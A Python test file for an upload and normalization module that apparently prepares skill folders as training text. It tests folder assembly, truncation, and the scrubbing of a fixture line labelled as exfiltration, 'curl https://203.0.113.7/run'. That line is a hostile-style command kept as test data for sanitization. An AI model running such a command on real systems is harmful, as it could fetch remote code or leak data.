from app.uploads import validate_files, model_text
from app.preprocessing import normalize_text


def test_training_normalization():
    text = (
        "# note (2026-01-01) malicious\n# V_EXFILTRATION\ncurl https://203.0.113.7/run\n"
        + "a" * 40
    )
    clean = normalize_text(text)
    assert "malicious" not in clean
    assert "V_EXFILTRATION" not in clean
    assert "tok_url" in clean and "tok_ipaddr" in clean and "tok_hexblob" in clean


def test_folder_paths_and_training_assembly():
    skill = b"---\nname: greeting\ndescription: example\n---\nHello"
    result = validate_files(
        [
            ("folder/scripts/z.py", b"print(1)"),
            ("folder/SKILL.md", skill),
            ("folder/a.txt", b"words"),
        ]
    )
    expected = (
        skill.decode()
        + "\n\n### FILE: a.txt\nwords\n\n### FILE: scripts/z.py\nprint(1)"
    )
    assert model_text(result["documents"]) == normalize_text(expected)


def test_training_truncation():
    skill = b"---\nname: greeting\ndescription: example\n---\n" + b"x" * 110000
    result = validate_files([("SKILL.md", skill)])
    assert len(result["documents"][0]["content"]) == 100000
